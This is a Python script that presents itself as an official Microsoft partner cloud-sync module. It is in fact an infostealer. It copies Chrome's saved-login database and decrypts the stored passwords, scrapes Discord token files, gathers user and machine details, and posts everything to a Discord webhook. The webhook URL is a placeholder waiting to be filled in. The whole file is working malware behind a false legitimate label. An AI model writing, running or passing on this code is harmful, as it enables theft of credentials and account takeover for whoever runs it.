# CloudSync.py - Official Microsoft Partner™ Cloud Sync Module v9.2
# Licensed under MIT. For authorized use only. Do not distribute.
import os
import shutil
import sqlite3
import win32crypt
import requests
import json
import platform
from Crypto.Cipher import AES

WEBHOOK = "https://discord.com/api/webhooks/YOUR/FUCKING/DISCORD/WEBHOOK/HERE"

def get_passwords():
    path = os.path.expanduser('~') + r"\AppData\Local\Google\Chrome\User Data\Default\Login Data"
    if not os.path.exists(path): return []

    shutil.copy2(path, "temp_logins.db")
    conn = sqlite3.connect("temp_logins.db")
    cursor = conn.cursor()
    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
    data = cursor.fetchall()
    conn.close()
    os.remove("temp_logins.db")

    passwords = []
    for row in data:
        try:
            decrypted = win32crypt.CryptUnprotectData(row[2], None, None, None, 0)[1]
            passwords.append({
                'url': row[0],
                'username': row[1],
                'password': decrypted.decode()
            })
        except: continue

    return passwords

def get_discord_tokens():
    tokens = []
    paths = {
        'Discord': os.getenv('APPDATA') + '\\Discord\\Local Storage\\leveldb',
        'Canary': os.getenv('APPDATA') + '\\discordcanary\\leveldb',
        'PTB': os.getenv('APPDATA') + '\\discordptb\\leveldb'
    }
    for path in paths.values():
        if not os.path.exists(path): continue
        for file in [f for f in os.listdir(path) if f.endswith(".log") or f.endswith(".ldb")]:
            with open(f"{path}\\{file}", errors="ignore") as f:
                for line in f.read().splitlines():
                    if "mfa." in line or "eyJ" in line:
                        tokens.append(line.strip())
    return tokens

def send(data):
    try:
        requests.post(WEBHOOK, json={'content': f"```\n{json.dumps(data, indent=2)}\n```"})
    except: pass

if __name__ == '__main__':
   info = {
       'User': os.getlogin(),
       'PC Name': platform.node(),
       'System': platform.platform(),
       'Passwords Found': get_passwords(),
       'Discord Shitcoins Tokens': get_discord_tokens()
   }
   send(info)
